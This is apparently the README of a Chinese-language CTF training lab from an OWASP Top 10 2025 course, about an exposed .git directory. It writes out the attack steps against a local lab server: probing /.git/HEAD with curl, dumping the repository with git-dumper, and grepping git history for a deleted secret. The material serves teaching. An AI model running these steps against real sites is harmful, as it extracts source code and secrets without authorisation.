# GIT Leak 1 (.git 目錄外洩)

## 題目詳情
- **.git source/secret leak training**

## 考點
- 安全設定錯誤 / 敏感資訊外洩(對應 OWASP 2025 A02)

## 說明
部署時不小心把 `.git` 版本庫一起放上線,且 Web 伺服器允許存取。
攻擊者可還原完整原始碼;更關鍵的是,曾被 commit 又刪除的 `secret.txt`(內含 flag)
仍留在 **git 歷史**中,可被挖出。

## 目標
還原 `.git`,從版本歷史中找出被刪除的 flag。

## 攻擊流程
```bash
# 1) 確認 .git 外洩
curl -s http://127.0.0.1:8095/.git/HEAD        # 回 "ref: refs/heads/master" 即中獎

# 2) 還原整個版本庫
pipx install git-dumper   # 或 pip install git-dumper
git-dumper http://127.0.0.1:8095/.git out/

# 3) 從歷史挖出被刪的機密
cd out && git log --oneline
git log -p | grep -i ctftraining        # 找到 secret.txt 的內容 = flag
```
> 瀏覽器可裝 **DotGit** 外掛,造訪網站即自動偵測 .git 外洩。

## 部署
```bash
docker compose up -d --build   # http://127.0.0.1:8095
```

## 版權
CSU OWASP Top 10 2025 教育訓練
